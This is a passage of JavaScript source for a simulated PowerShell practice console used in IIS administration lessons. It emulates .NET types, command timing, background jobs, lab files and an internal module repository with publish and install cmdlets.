      '-a----        ' + fmtDate(daysAgo(6), 'M/d/yyyy') + '   2:00 AM          88213 nightly.csv', '**********************', 'Windows PowerShell transcript end', '**********************'].join('\r\n') + '\r\n', 6);
    file('C:\\Lab\\Transcripts\\PowerShell_transcript.LAB-WEB01.' + isoDay(daysAgo(2)).replace(/-/g, '') + '.txt', [
      '**********************', 'Windows PowerShell transcript start', 'Username: LAB\\Test', '**********************', 'PS C:\\Users\\Test> Get-Service -Name W3SVC', '', 'Status   Name               DisplayName', '------   ----               -----------', 'Running  W3SVC              World Wide Web Publishing Service', '**********************', 'Windows PowerShell transcript end', '**********************'].join('\r\n') + '\r\n', 2);
    [[3, 'LAB-WEB01', '10.10.20.21', 7], [4, 'LAB-WEB01', '10.10.20.21', 13], [3, 'LAB-WEB02', '10.10.20.22', 19]].forEach(function (x) {
      file('C:\\Lab\\WebLogs\\iis\\' + x[1] + '_u_ex' + ymd(daysAgo(x[0])) + '.log', i3BusyLog(daysAgo(x[0]), x[2], x[3]), x[0]);
    });
    return fs;
  };


  // ---- a few more .NET static members for the Expert .NET lesson ----
  var _staticX4 = Session.prototype.staticMember;
  Session.prototype.staticMember = function (type, name) {
    var t = type.toLowerCase().replace(/^system\./, ''), n = name.toLowerCase(), self = this, SM = function (fn) { return { __type: 'StaticMethod', fn: fn }; };
    if (t === 'io.path') {
      var leaf = function (p) { p = toStr(p); var i = Math.max(p.lastIndexOf('\\'), p.lastIndexOf('/')); return p.substr(i + 1); };
      var m = {
        getfilename: leaf,
        getextension: function (p) { var l = leaf(p), i = l.lastIndexOf('.'); return i > 0 ? l.substr(i) : ''; },
        getfilenamewithoutextension: function (p) { var l = leaf(p), i = l.lastIndexOf('.'); return i > 0 ? l.substr(0, i) : l; },
        getdirectoryname: function (p) { p = toStr(p); var i = p.lastIndexOf('\\'); return i > 0 ? p.substr(0, i) : null; },
        changeextension: function (p, e) { p = toStr(p); var l = leaf(p), i = l.lastIndexOf('.'); var base = i > 0 ? p.substr(0, p.length - l.length + i) : p; return base + (toStr(e).charAt(0) === '.' ? '' : '.') + toStr(e); },
        gettempfilename: function () { var f = 'C:\\Users\\' + self.user + '\\AppData\\Local\\Temp\\tmp' + Math.floor(Math.random() * 65535).toString(16).toUpperCase() + '.tmp'; self.writeFile(f, ''); return f; },
        getrandomfilename: function () { return Math.random().toString(36).substr(2, 8) + '.' + Math.random().toString(36).substr(2, 3); }
      };
      if (m[n]) return SM(m[n]);
    }
    if (t === 'io.file') {
      var need = function (p) { var nd = self.node(toStr(p)); if (!nd || nd.type !== 'file') throw new PSError('Exception calling "' + name + '" with "1" argument(s): "Could not find file \'' + toStr(p) + '\'."'); return nd; };
      if (n === 'readalltext') return SM(function (p) { return need(p).content || ''; });
      if (n === 'readalllines') return SM(function (p) { return (need(p).content || '').replace(/\r?\n$/, '').split(/\r?\n/); });
      if (n === 'writealltext') return SM(function (p, c) { self.writeFile(toStr(p), toStr(c)); });
      if (n === 'appendalltext') return SM(function (p, c) { self.writeFile(toStr(p), toStr(c), true); });
    }
    if (t === 'guid' && n === 'newguid') return SM(function () { return 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, function (c) { var r = Math.random() * 16 | 0; return (c === 'x' ? r : (r & 3 | 8)).toString(16); }); });
    if (t === 'guid' && n === 'empty') return '00000000-0000-0000-0000-000000000000';
    if (t === 'environment' && n === 'processorcount') return 4;
    if (t === 'environment' && n === 'newline') return '\r\n';
    if (t === 'environment' && n === 'getenvironmentvariable') return SM(function (v) { var r = self.vars['env:' + toStr(v).toLowerCase()]; return r === undefined ? null : r; });
    if (t === 'net.dns' && n === 'gethostaddresses') return SM(function (h) {
      var map = { 'lab-web01': '10.10.20.21', 'lab-web02': '10.10.20.22', 'lab-sql01': '10.10.20.31', 'localhost': '127.0.0.1' }, k = toStr(h).split('.')[0].toLowerCase();
      if (!map[k]) throw new PSError('Exception calling "GetHostAddresses" with "1" argument(s): "No such host is known"');
      return [{ __type: 'IPAddress', IPAddressToString: map[k], AddressFamily: 'InterNetwork' }];
    });
    return _staticX4.call(this, type, name);
  };


  // ---- pretend timing, so Measure-Command shows the differences real PowerShell would ----
  // The practice console runs in a browser, so its own speed says nothing about real
  // PowerShell. Slow operations add simulated milliseconds, and Measure-Command reports them.
  Session.prototype.simCost = function (ms) { this._simMs = (this._simMs || 0) + ms; };
  function x4Wrap(name, fn) { var orig = COMMANDS[name].impl; COMMANDS[name].impl = function (b, input, ctx) { return fn.call(this, orig, b, input, ctx); }; }
  x4Wrap('measure-command', function (orig, b, input, ctx) {
    var before = this._simMs || 0, t0 = Date.now();
    orig.call(this, b, input, ctx);
    var real = Date.now() - t0, ms = Math.round(real * 0.2 + ((this._simMs || 0) - before) + 2 + Math.random() * 6);
    var ts = makeTimeSpan(ms); ts.Ticks = ms * 10000; return ts;
  });
  x4Wrap('foreach-object', function (orig, b, input, ctx) { if (input) this.simCost(input.length * 0.012); return orig.call(this, b, input, ctx); });
  x4Wrap('where-object', function (orig, b, input, ctx) { if (input) this.simCost(input.length * 0.008); return orig.call(this, b, input, ctx); });
  x4Wrap('start-sleep', function (orig, b, input, ctx) {
    var v = b.has('Milliseconds') ? Number(b.get('Milliseconds')) : Number(b.get('Seconds', 0) || 0) * 1000;
    this.simCost(isNaN(v) ? 0 : v); return orig.call(this, b, input, ctx);
  });
  x4Wrap('test-connection', function (orig, b, input, ctx) {
    var self = this, count = b.has('Count') ? Number(b.get('Count')) : 4;
    toArr(b.get('ComputerName', 0)).forEach(function (n) { self.simCost(LAB_SERVERS.indexOf(toStr(n).toLowerCase()) >= 0 ? 8 + (count - 1) * 1000 : 2300); });
    return orig.call(this, b, input, ctx);
  });
  x4Wrap('invoke-command', function (orig, b, input, ctx) {
    if (b.has('ComputerName') || b.has('Session')) {
      var n = toArr(b.get('ComputerName') || b.get('Session')).length, bad = toArr(b.get('ComputerName') || []).filter(function (c) { return LAB_SERVERS.indexOf(toStr(c).toLowerCase()) < 0; }).length;
      // Remote computers run at the same time, so the cost is about one connection, not one each.
      this.simCost((b.has('Session') ? 20 : 160) + n * 12 + (bad ? 2100 : 0));
    }
    return orig.call(this, b, input, ctx);
  });
  x4Wrap('get-service', function (orig, b, input, ctx) { if (b.has('ComputerName')) this.simCost(toArr(b.get('ComputerName')).length * 110); var r = orig.call(this, b, input, ctx); this.simCost(toArr(r).length * 0.05); return r; });
  x4Wrap('get-ciminstance', function (orig, b, input, ctx) {
    var r = orig.call(this, b, input, ctx), n = toArr(r).length;
    if (b.has('CimSession')) this.simCost(toArr(b.get('CimSession')).length * 14 + n * 0.6);
    else if (b.has('ComputerName')) this.simCost(toArr(b.get('ComputerName')).length * 140 + n * 0.6);
    else this.simCost(6 + n * 0.3);
    return r;
  });
  x4Wrap('new-cimsession', function (orig, b, input, ctx) { this.simCost(120 + toArr(b.get('ComputerName', 0) || []).length * 15); return orig.call(this, b, input, ctx); });
  // Jobs really run at once in the practice console, but they show as Running until enough
  // pretend time has passed, so Get-Job -State Running, Wait-Job and throttling behave.
  x4Wrap('start-job', function (orig, b, input, ctx) {
    var before = this._simMs || 0, job = orig.call(this, b, input, ctx);
    var body = (this._simMs || 0) - before; this._simMs = before + 30;
    if (job) { job.__final = job.State; job.__finalMore = job.HasMoreData; job.__endAt = this._simMs + body + 420; job.State = 'Running'; }
    return job;
  });
  function x4Refresh(session) {
    var now = session._simMs || 0;
    session.jobs().forEach(function (j) { if (j.__endAt !== undefined && j.State === 'Running' && now >= j.__endAt) j.State = j.__final; });
  }
  function x4WaitJobs(session, jobs, timeoutMs) {
    var latest = session._simMs || 0, start = latest;
    toArr(jobs).forEach(function (j) { if (j && j.State === 'Running' && j.__endAt > latest) latest = j.__endAt; });
    if (timeoutMs !== undefined && latest - start > timeoutMs) latest = start + timeoutMs;
    session._simMs = latest; x4Refresh(session);
  }
  x4Wrap('get-job', function (orig, b, input, ctx) {
    x4Refresh(this);
    var st = b.has('State') ? toStr(b.get('State')).toLowerCase() : null, b2 = b;
    if (st) { b2 = Object.create(b); b2.has = function (n) { return /^state$/i.test(n) ? false : b.has(n); }; }
    var r = toArr(orig.call(this, b2, input, ctx));
    return st ? r.filter(function (j) { return toStr(j.State).toLowerCase() === st; }) : r;
  });
  x4Wrap('wait-job', function (orig, b, input, ctx) {
    x4Refresh(this);
    var r = toArr(orig.call(this, b, input, ctx));
    x4WaitJobs(this, r, b.has('Timeout') ? Number(b.get('Timeout')) * 1000 : undefined);
    return b.has('Timeout') ? r.filter(function (j) { return j.State !== 'Running'; }) : r;
  });
  x4Wrap('receive-job', function (orig, b, input, ctx) {
    x4Refresh(this);
    var jobs = input && input.length ? input : (b.has('Job') ? toArr(b.get('Job')) : null);
    if (b.sw('Wait')) x4WaitJobs(this, jobs || this.jobs());
    var running = toArr(jobs || this.jobs()).filter(function (j) { return j && j.State === 'Running'; });
    if (!running.length) return orig.call(this, b, input, ctx);
    // Still-running jobs have nothing to hand over yet.
    var keep = running.map(function (j) { var m = j.HasMoreData; j.HasMoreData = false; return [j, m]; });
    try { return orig.call(this, b, input, ctx); } finally { keep.forEach(function (k) { k[0].HasMoreData = k[1]; }); }
  });


  var _makeFsX4 = makeFs;
  makeFs = function () {
    var fs = _makeFsX4(), d = daysAgo(9, 10);
    fs['c:\\lab\\scripts\\get-slowreport.ps1'] = { type: 'file', path: 'C:\\Lab\\Scripts\\Get-SlowReport.ps1', content: '# Builds a morning report: server details and the number of server errors\r\n# in the IIS logs. It works, but it\'s slow. (Day 13 lab)\r\n$servers = \'LAB-WEB01\', \'LAB-WEB02\', \'LAB-SQL01\'\r\n$report = @()\r\nforeach ($server in $servers) {\r\n    if (Test-Connection -ComputerName $server -Quiet) {\r\n        $os = Get-CimInstance -ComputerName $server -ClassName Win32_OperatingSystem\r\n        $services = Get-CimInstance -ComputerName $server -ClassName Win32_Service\r\n        $stopped = $services | Where-Object { $_.StartMode -eq \'Auto\' -and $_.State -ne \'Running\' }\r\n        $disks = Get-CimInstance -ComputerName $server -ClassName Win32_LogicalDisk | Where-Object { $_.DriveType -eq 3 }\r\n        $report += [pscustomobject]@{\r\n            Server      = $server\r\n            LastBoot    = $os.LastBootUpTime\r\n            StoppedAuto = ($stopped.Name -join \', \')\r\n            Disks       = ($disks.DeviceID -join \', \')\r\n        }\r\n    }\r\n}\r\n$errors = @()\r\nforeach ($file in Get-ChildItem -Path C:\\Lab\\WebLogs\\iis -Filter *.log) {\r\n    foreach ($line in Get-Content -Path $file.FullName) {\r\n        if ($line -match \' 500 \\d+ \\d+ \\d+$\') { $errors += $line }\r\n    }\r\n}\r\n$report\r\n"Server errors in the logs: $($errors.Count)"\r\n', mtime: d, ctime: d };
    return fs;
  };


  // Windows Forms can't show a window in a browser: say so plainly.
  var X4_FORMS = "Windows Forms windows can't open in the practice console, because it runs in your browser. Run this part on your lab VM.";
  x4Wrap('new-object', function (orig, b, input, ctx) {
    var tn = toStr(b.get('TypeName', 0) || '');
    if (/windows\.forms|^(system\.)?drawing\./i.test(tn)) throw new PSError(X4_FORMS, 'unsupported');
    return orig.call(this, b, input, ctx);
  });
  var _staticX4b = Session.prototype.staticMember;
  Session.prototype.staticMember = function (type, name) {
    if (/windows\.forms|^(system\.)?drawing\./i.test(type)) throw new PSError(X4_FORMS, 'unsupported');
    return _staticX4b.call(this, type, name);
  };


  // ---- more core .NET types for the Expert .NET lesson ----
  function x4Uri(u) {
    var m = /^([a-z][a-z0-9+.-]*):\/\/([^\/:?#]+)(?::(\d+))?([^?#]*)(\?[^#]*)?/i.exec(toStr(u));
    if (!m) throw new PSError('Cannot convert value "' + toStr(u) + '" to type "System.Uri". Error: "Invalid URI: The format of the URI could not be determined."');
    var def = { http: 80, https: 443, ftp: 21 }[m[1].toLowerCase()] || -1;
    return { __type: 'Uri', AbsoluteUri: toStr(u), Scheme: m[1].toLowerCase(), Host: m[2].toLowerCase(), Port: m[3] ? Number(m[3]) : def, AbsolutePath: m[4] || '/', Query: m[5] || '', IsDefaultPort: !m[3] || Number(m[3]) === def };
  }
  DEFAULT_PROPS.Uri = ['AbsolutePath', 'AbsoluteUri', 'Host', 'Port', 'Query', 'Scheme'];
  var _castX4 = Session.prototype.cast;
  Session.prototype.cast = function (type, v) {
    var t = toStr(type).toLowerCase().replace(/^system\./, '');
    if (t === 'uri' && typeof v === 'string') return x4Uri(v);
    return _castX4.call(this, type, v);
  };
  function x4ParseDate(text, fmt) {
    text = toStr(text); var m;
    if (fmt) {
      var f = toStr(fmt), map = { yyyy: '(\\d{4})', MM: '(\\d{2})', dd: '(\\d{2})', HH: '(\\d{2})', mm: '(\\d{2})', ss: '(\\d{2})' }, order = [];
      var re = new RegExp('^' + f.replace(/yyyy|MM|dd|HH|mm|ss/g, function (k) { order.push(k); return map[k]; }).replace(/\./g, '\\.') + '$');
      m = re.exec(text);
      if (!m) throw new PSError('Exception calling "ParseExact" with "3" argument(s): "String \'' + text + '\' was not recognized as a valid DateTime."');
      var v = { yyyy: 1, MM: 1, dd: 1, HH: 0, mm: 0, ss: 0 }; order.forEach(function (k, i) { v[k] = Number(m[i + 1]); });
      return new Date(v.yyyy, v.MM - 1, v.dd, v.HH, v.mm, v.ss);
    }
    if ((m = /^(\d{4})-(\d{2})-(\d{2})(?:[ T](\d{2}):(\d{2})(?::(\d{2}))?)?$/.exec(text))) return new Date(+m[1], m[2] - 1, +m[3], +(m[4] || 0), +(m[5] || 0), +(m[6] || 0));
    if ((m = /^(\d{1,2})\/(\d{1,2})\/(\d{4})(?: (\d{1,2}):(\d{2})(?::(\d{2}))?\s*(AM|PM)?)?$/i.exec(text))) { var h = +(m[4] || 0); if (m[7] && /pm/i.test(m[7]) && h < 12) h += 12; if (m[7] && /am/i.test(m[7]) && h === 12) h = 0; return new Date(+m[3], m[1] - 1, +m[2], h, +(m[5] || 0), +(m[6] || 0)); }
    throw new PSError('Exception calling "Parse" with "1" argument(s): "String \'' + text + '\' was not recognized as a valid DateTime."');
  }
  var _staticX4c = Session.prototype.staticMember;
  Session.prototype.staticMember = function (type, name) {
    var t = type.toLowerCase().replace(/^system\./, ''), n = name.toLowerCase(), SM = function (fn) { return { __type: 'StaticMethod', fn: fn }; };
    if (t === 'datetime' && n === 'parse') return SM(function (x) { return x4ParseDate(x); });
    if (t === 'datetime' && n === 'parseexact') return SM(function (x, f) { return x4ParseDate(x, f); });
    if (t === 'datetime' && n === 'daysinmonth') return SM(function (y, m) { return new Date(Number(y), Number(m), 0).getDate(); });
    if (t === 'string' && n === 'join') return SM(function (sep) { var rest = Array.prototype.slice.call(arguments, 1); if (rest.length === 1) rest = toArr(rest[0]); return rest.map(toStr).join(toStr(sep)); });
    if (t === 'string' && n === 'isnullorwhitespace') return SM(function (x) { return x === null || x === undefined || toStr(x).trim() === ''; });
    if (t === 'string' && n === 'format') return SM(function (f) { return formatOp(toStr(f), Array.prototype.slice.call(arguments, 1)); });
    if (t === 'timespan' && /^from(days|hours|minutes|seconds|milliseconds)$/.test(n)) {
      var mult = { fromdays: 86400000, fromhours: 3600000, fromminutes: 60000, fromseconds: 1000, frommilliseconds: 1 }[n];
      return SM(function (x) { var ts = makeTimeSpan(Number(x) * mult); ts.Ticks = Number(x) * mult * 10000; return ts; });
    }
    if ((t === 'int' || t === 'int32') && n === 'parse') return SM(function (x) { if (!/^\s*[+-]?\d+\s*$/.test(toStr(x))) throw new PSError('Exception calling "Parse" with "1" argument(s): "Input string was not in a correct format."'); return parseInt(toStr(x), 10); });
    if ((t === 'int' || t === 'int32') && n === 'maxvalue') return 2147483647;
    if ((t === 'int' || t === 'int32') && n === 'minvalue') return -2147483648;
    if (t === 'net.ipaddress' && n === 'parse') return SM(function (x) {
      var ok = /^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})$/.exec(toStr(x));
      if (!ok || ok.slice(1).some(function (o) { return Number(o) > 255; })) throw new PSError('Exception calling "Parse" with "1" argument(s): "An invalid IP address was specified."');
      return { __type: 'IPAddress', IPAddressToString: toStr(x), AddressFamily: 'InterNetwork' };
    });
    if (t === 'uri' && n === 'new') return SM(function (u) { return x4Uri(u); });
    return _staticX4c.call(this, type, name);
  };
  // PowerShell classes and enums: not in the practice console.
  var _runCmdX4 = Session.prototype.runCommand;
  Session.prototype.runCommand = function (el, input, isFirst) {
    if (el && !el.callee && /^(class|enum)$/i.test(toStr(el.name))) throw new PSError("PowerShell classes and enums aren't in the practice console. Try this block on your lab VM.", 'unsupported');
    return _runCmdX4.call(this, el, input, isFirst);
  };


  // Preference variables have defaults even before anyone sets them.
  var X4_PREFS = { confirmpreference: 'High', erroractionpreference: 'Continue', verbosepreference: 'SilentlyContinue', warningpreference: 'Continue', debugpreference: 'SilentlyContinue', whatifpreference: false, informationpreference: 'SilentlyContinue' };
  var _getVarX4 = Session.prototype.getVar;
  Session.prototype.getVar = function (name) {
    var v = _getVarX4.apply(this, arguments);
    if ((v === undefined || v === null) && typeof name === 'string' && X4_PREFS.hasOwnProperty(name.toLowerCase())) return X4_PREFS[name.toLowerCase()];
    return v;
  };


  // about_ topics shipped in a module's en-US folder.
  x4Wrap('get-help', function (orig, b, input, ctx) {
    var nm = toStr(b.get('Name', 0) || '');
    if (/^about_/i.test(nm)) {
      var self = this, hit = null;
      Object.keys(this.fs).forEach(function (k) { var n = self.fs[k]; if (!hit && n.type === 'file' && /\\modules\\[^\\]+\\en-us\\[^\\]+\.help\.txt$/i.test(n.path) && self.leafOf(n.path).toLowerCase() === nm.toLowerCase() + '.help.txt') hit = n; });
      if (hit) return (hit.content || '').replace(/\r?\n$/, '').split(/\r?\n/);
    }
    return orig.call(this, b, input, ctx);
  });


  // Get-Command -Module loads a module from the Modules folder first, as real PowerShell does.
  x4Wrap('get-command', function (orig, b, input, ctx) {
    if (b.has('Module')) {
      var self = this;
      toArr(b.get('Module')).forEach(function (m) {
        var name = toStr(m), psm = self.node('C:\\Program Files\\WindowsPowerShell\\Modules\\' + name + '\\' + name + '.psm1');
        if (psm && !(self._x4Loaded || {})[name.toLowerCase()]) {
          (self._x4Loaded = self._x4Loaded || {})[name.toLowerCase()] = true;
          try { self.runSub('Import-Module ' + name); } catch (e) { }
        }
      });
    }
    return orig.call(this, b, input, ctx);
  });


  // ---- an internal module repository on a file share ----
  var _makeFsX4b = makeFs;
  makeFs = function () {
    var fs = _makeFsX4b(), d = daysAgo(60, 9);
    fs['\\\\lab-fs01\\psrepo'] = { type: 'dir', path: '\\\\LAB-FS01\\PSRepo', mtime: d, ctime: d };
    return fs;
  };
  Session.prototype.psRepos = function () {
    return this._psRepos || (this._psRepos = [{ __type: 'PSRepository', Name: 'PSGallery', InstallationPolicy: 'Untrusted', SourceLocation: 'https://www.powershellgallery.com/api/v2' }]);
  };
  DEFAULT_PROPS.PSRepository = ['Name', 'InstallationPolicy', 'SourceLocation'];
  DEFAULT_PROPS.PSRepositoryItemInfo = ['Version', 'Name', 'Repository', 'Description'];
  function x4Repo(session, name) {
    var r = session.psRepos().filter(function (x) { return x.Name.toLowerCase() === toStr(name).toLowerCase(); })[0];
    if (!r) throw new PSError("Unable to find repository '" + toStr(name) + "'. Use Get-PSRepository to see all available repositories.");
    return r;
  }
  function x4Packages(session, repo) {
    var dir = repo.SourceLocation.toLowerCase(), out = [];
    Object.keys(session.fs).forEach(function (k) {
      var n = session.fs[k];
      if (n.type === 'file' && k.indexOf(dir + '\\') === 0 && /\.nupkg$/i.test(k)) { try { var pk = JSON.parse(n.content); pk.__file = n.path; out.push(pk); } catch (e) { } }
    });
    return out;
  }
  function x4VerCmp(a, b) { var x = toStr(a).split('.').map(Number), y = toStr(b).split('.').map(Number); for (var i = 0; i < 4; i++) { var d = (x[i] || 0) - (y[i] || 0); if (d) return d; } return 0; }
  def('Register-PSRepository', 'Registers a module repository, such as a folder on a file share, so modules can be published to it and installed from it.', function (b) {
    var name = toStr(b.get('Name', 0)), src = toStr(b.get('SourceLocation') || '');
    if (!name || !src) throw new PSError('Register-PSRepository needs -Name and -SourceLocation.');
    if (this.psRepos().some(function (r) { return r.Name.toLowerCase() === name.toLowerCase(); })) throw new PSError("Register-PSRepository : The repository '" + name + "' already exists.");
    var nd = this.node(src);
    if (!/^https?:/i.test(src) && (!nd || nd.type !== 'dir')) throw new PSError("Register-PSRepository : The specified Uri '" + src + "' for parameter 'SourceLocation' is an invalid Web Uri. Please ensure that it meets the Web Uri requirements.");
    this.psRepos().push({ __type: 'PSRepository', Name: name, InstallationPolicy: b.has('InstallationPolicy') ? toStr(b.get('InstallationPolicy')) : 'Untrusted', SourceLocation: nd ? nd.path : src });
    return [];
  });
  def('Get-PSRepository', 'Lists the registered module repositories.', function (b) {
    var n = b.get('Name', 0), list = this.psRepos();
    if (n !== undefined) { var re = wildToRe(n); list = list.filter(function (r) { return re.test(r.Name); }); }
    return list;
  });
  def('Unregister-PSRepository', 'Removes a registered module repository.', function (b) { var r = x4Repo(this, b.get('Name', 0)); this._psRepos = this.psRepos().filter(function (x) { return x !== r; }); return []; });
  def('Set-PSRepository', 'Changes a registered repository, such as whether it is trusted.', function (b) { var r = x4Repo(this, b.get('Name', 0)); if (b.has('InstallationPolicy')) r.InstallationPolicy = toStr(b.get('InstallationPolicy')); return []; });
  def('Update-ModuleManifest', 'Changes values in an existing module manifest, such as the version.', function (b) {
    var p = toStr(b.get('Path', 0)), nd = this.node(p);
    if (!nd) throw new PSError("Update-ModuleManifest : Cannot find path '" + this.resolvePath(p) + "' because it does not exist.");
    var c = nd.content;
    if (b.has('ModuleVersion')) c = c.replace(/(ModuleVersion\s*=\s*')[^']*(')/, '$1' + toStr(b.get('ModuleVersion')) + '$2');
    if (b.has('Description')) c = c.replace(/(Description\s*=\s*')[^']*(')/, '$1' + toStr(b.get('Description')).replace(/'/g, "''") + '$2');
    if (b.has('ReleaseNotes')) c = /ReleaseNotes\s*=/.test(c) ? c.replace(/(ReleaseNotes\s*=\s*')[^']*(')/, '$1' + toStr(b.get('ReleaseNotes')).replace(/'/g, "''") + '$2') : c.replace(/\r?\n\}\s*$/, "\r\n# Release notes for this version\r\nReleaseNotes = '" + toStr(b.get('ReleaseNotes')).replace(/'/g, "''") + "'\r\n\r\n}\r\n");
    if (b.sw('WhatIf')) { this.emitText('What if: Performing the operation "Update" on target "' + nd.path + '".'); return []; }
    this.writeFile(nd.path, c, false);
    return [];
  });
  def('Publish-Module', 'Publishes a module to a repository so others can install it.', function (b) {
    var self = this, repo = x4Repo(this, b.has('Repository') ? b.get('Repository') : 'PSGallery');
    if (/powershellgallery/i.test(repo.SourceLocation)) throw new PSError("Publish-Module : This lab only publishes to the internal file share. Work modules must never go to the public PowerShell Gallery. Use -Repository with your file-share repository.");
    var dir;
    if (b.has('Path')) dir = this.node(toStr(b.get('Path')));
    else { var nm = toStr(b.get('Name', 0)); this.modulePaths().some(function (mp) { var d = self.node(mp + '\\' + nm); if (d) { dir = d; return true; } return false; }); }
    if (!dir || dir.type !== 'dir') throw new PSError("Publish-Module : The specified module '" + toStr(b.get('Name', 0) || b.get('Path')) + "' was not published because no module with that name was found in any module directory.");
    var name = this.leafOf(dir.path), man = this.node(dir.path + '\\' + name + '.psd1');
    if (!man) throw new PSError("Publish-Module : The module '" + name + "' has no manifest (" + name + ".psd1). Create one with New-ModuleManifest before publishing.");
    var ver = toStr(psd1Value(man.content, 'ModuleVersion') || ''), desc = toStr(psd1Value(man.content, 'Description') || ''), author = toStr(psd1Value(man.content, 'Author') || '');
    if (!desc) throw new PSError("Publish-Module : The module manifest '" + man.path + "' is missing a Description. Add one before publishing.");
    if (x4Packages(this, repo).some(function (pk) { return pk.Name.toLowerCase() === name.toLowerCase() && x4VerCmp(pk.Version, ver) === 0; }))
      throw new PSError("Publish-Module : The module '" + name + "' with version '" + ver + "' cannot be published as the current version '" + ver + "' is already available in the repository '" + repo.SourceLocation + "'. Raise ModuleVersion in the manifest first.");
    var files = {};
    Object.keys(this.fs).forEach(function (k) { var n = self.fs[k]; if (n.type === 'file' && k.indexOf(dir.path.toLowerCase() + '\\') === 0) files[n.path.substr(dir.path.length + 1)] = n.content; });
    var target = repo.SourceLocation + '\\' + name + '.' + ver + '.nupkg';
    if (b.sw('WhatIf')) { this.emitText('What if: Performing the operation "Publish-Module" on target "Version \'' + ver + '\' of module \'' + name + '\'".'); return []; }
    this.writeFile(target, JSON.stringify({ Name: name, Version: ver, Description: desc, Author: author, Files: files }), false);
    if (b.sw('Verbose')) this.emitText("VERBOSE: Successfully published module '" + name + "' to the module publish location '" + repo.SourceLocation + "'.", 'warn');
    return [];
  });
  def('Find-Module', 'Finds modules in a repository.', function (b) {
    var self = this, repos = b.has('Repository') ? toArr(b.get('Repository')).map(function (r) { return x4Repo(self, r); }) : this.psRepos().filter(function (r) { return !/powershellgallery/i.test(r.SourceLocation); });
    var n = b.get('Name', 0), re = n === undefined ? null : wildToRe(n), out = [];
    repos.forEach(function (repo) {
      var pk = x4Packages(self, repo).filter(function (p) { return !re || re.test(p.Name); });
      if (!b.sw('AllVersions')) { var best = {}; pk.forEach(function (p) { var k = p.Name.toLowerCase(); if (!best[k] || x4VerCmp(p.Version, best[k].Version) > 0) best[k] = p; }); pk = Object.keys(best).map(function (k) { return best[k]; }); }
      pk.sort(function (a, c) { return a.Name.localeCompare(c.Name) || x4VerCmp(c.Version, a.Version); }).forEach(function (p) { out.push({ __type: 'PSRepositoryItemInfo', Version: p.Version, Name: p.Name, Repository: repo.Name, Description: p.Description, Author: p.Author }); });
    });
    if (!out.length && n !== undefined) throw new PSError("Find-Module : No match was found for the specified search criteria and module name '" + toStr(n) + "'. Try Get-PSRepository to see all available registered module repositories.");
    return out;
  });
  def('Install-Module', 'Installs a module from a repository.', function (b) {
    var self = this, n = toStr(b.get('Name', 0)), repos = b.has('Repository') ? [x4Repo(this, b.get('Repository'))] : this.psRepos().filter(function (r) { return !/powershellgallery/i.test(r.SourceLocation); });
    var pick = null, repo = null;
    repos.forEach(function (r) { x4Packages(self, r).forEach(function (p) {
      if (p.Name.toLowerCase() !== n.toLowerCase()) return;
      if (b.has('RequiredVersion') && x4VerCmp(p.Version, b.get('RequiredVersion')) !== 0) return;
      if (!pick || x4VerCmp(p.Version, pick.Version) > 0) { pick = p; repo = r; }
    }); });
    if (!pick) throw new PSError("Install-Module : No match was found for the specified search criteria and module name '" + n + "'. Try Get-PSRepository to see all available registered module repositories.");
    var scope = b.has('Scope') ? toStr(b.get('Scope')) : 'AllUsers';
    var root = (/currentuser/i.test(scope) ? this.home + '\\Documents\\WindowsPowerShell\\Modules' : 'C:\\Program Files\\WindowsPowerShell\\Modules') + '\\' + pick.Name + '\\' + pick.Version;
    if (this.node(root) && !b.sw('Force')) { this.emitText("WARNING: Version '" + pick.Version + "' of module '" + pick.Name + "' is already installed at '" + root + "'. To reinstall, add -Force.", 'warn'); return []; }
    if (b.sw('WhatIf')) { this.emitText('What if: Performing the operation "Install-Module" on target "Version \'' + pick.Version + '\' of module \'' + pick.Name + '\'".'); return []; }
    if (repo.InstallationPolicy !== 'Trusted' && !b.sw('Force')) {
      this.emitText("Untrusted repository\nYou are installing the modules from an untrusted repository. If you trust this repository, change its InstallationPolicy value by running the Set-PSRepository cmdlet. Are you sure you want to install the modules from '" + repo.Name + "'?\n[Y] Yes  [A] Yes to All  [N] No  [L] No to All  [S] Suspend  [?] Help (default is \"N\"):", 'out');
      this.emitText('(Practice console: a real window waits for your answer here. Pretending you typed Y.)', 'note');
    }
    var mk = function (p) { var parts = p.split('\\'), acc = ''; parts.forEach(function (x, i) { acc = i ? acc + '\\' + x : x; if (i && !self.node(acc)) self.fs[acc.toLowerCase()] = { type: 'dir', path: acc, mtime: new Date(), ctime: new Date() }; }); };
    mk(root);
    Object.keys(pick.Files).forEach(function (rel) { var full = root + '\\' + rel; mk(full.substr(0, full.lastIndexOf('\\'))); self.writeFile(full, pick.Files[rel], false); });
    return [];
  });

  // =====================================================================
  //  IIS administration, Days 11 to 15: Failed Request Tracing, counters,
  //  compression and caching, configuration backups, a clean third web
  //  server (LAB-WEB03), data files, and the LabShop capstone.
  // =====================================================================
  LAB_SERVERS.push('lab-web03');
  function w5Dir(session, p) {
    var parts = p.split('\\'), start = /^\\\\/.test(p) ? 4 : 1, cur = parts.slice(0, start).join('\\');
    for (var i = start; i < parts.length; i++) {
      cur += '\\' + parts[i];
      if (!session.fs[cur.toLowerCase()]) session.fs[cur.toLowerCase()] = { type: 'dir', path: cur, mtime: new Date(), ctime: new Date() };
    }
  }
  function w5Root(h) { return h === COMPUTER ? 'C:' : '\\\\' + h + '\\C$'; }
  var W5_APPHOST3 = ['<?xml version="1.0" encoding="UTF-8"?>', '<!-- Lab copy, trimmed for the course: a fresh server with IIS installed and nothing else. -->', '<configuration>',
    '  <system.applicationHost>', '    <applicationPools>', '      <add name="DefaultAppPool" managedRuntimeVersion="v4.0" />',
    '      <applicationPoolDefaults managedRuntimeVersion="v4.0">', '        <processModel identityType="ApplicationPoolIdentity" />', '      </applicationPoolDefaults>', '    </applicationPools>',
    '    <sites>', '      <site name="Default Web Site" id="1">', '        <application path="/" applicationPool="DefaultAppPool">', '          <virtualDirectory path="/" physicalPath="%SystemDrive%\\inetpub\\wwwroot" />', '        </application>',
    '        <bindings>', '          <binding protocol="http" bindingInformation="*:80:" />', '        </bindings>', '      </site>',
    '      <siteDefaults>', '        <logFile logFormat="W3C" directory="%SystemDrive%\\inetpub\\logs\\LogFiles" localTimeRollover="false" />', '      </siteDefaults>', '    </sites>',
    '  </system.applicationHost>', '  <system.webServer>', '    <directoryBrowse enabled="false" />', '    <httpErrors errorMode="DetailedLocalOnly" />',
